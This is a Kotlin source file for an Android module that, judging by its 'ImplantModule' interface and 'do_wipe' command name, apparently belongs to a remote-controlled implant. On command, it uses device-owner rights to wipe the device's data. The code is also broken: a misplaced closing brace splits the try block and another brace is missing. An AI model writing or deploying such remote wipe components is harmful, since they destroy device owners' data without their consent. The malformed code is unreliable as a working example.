package com.platform.agent.modules

import android.content.Context
import com.platform.agent.oem.DeviceOwnerHelper
import org.json.JSONObject

object DeviceOwnerWipeModule : ImplantModule {
    override val commandName = "do_wipe"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val reason = params.optString("reason", "do_wipe")
            val result = DeviceOwnerHelper.wipe(context, reason)
    }
            if (result is JSONObject && !result.has("ok")) result.put("ok", true)
            result
        } catch (e: Exception) {
            JSONObject().put("ok", false).put("error", e.message ?: "do_wipe_failed")
        }
    }
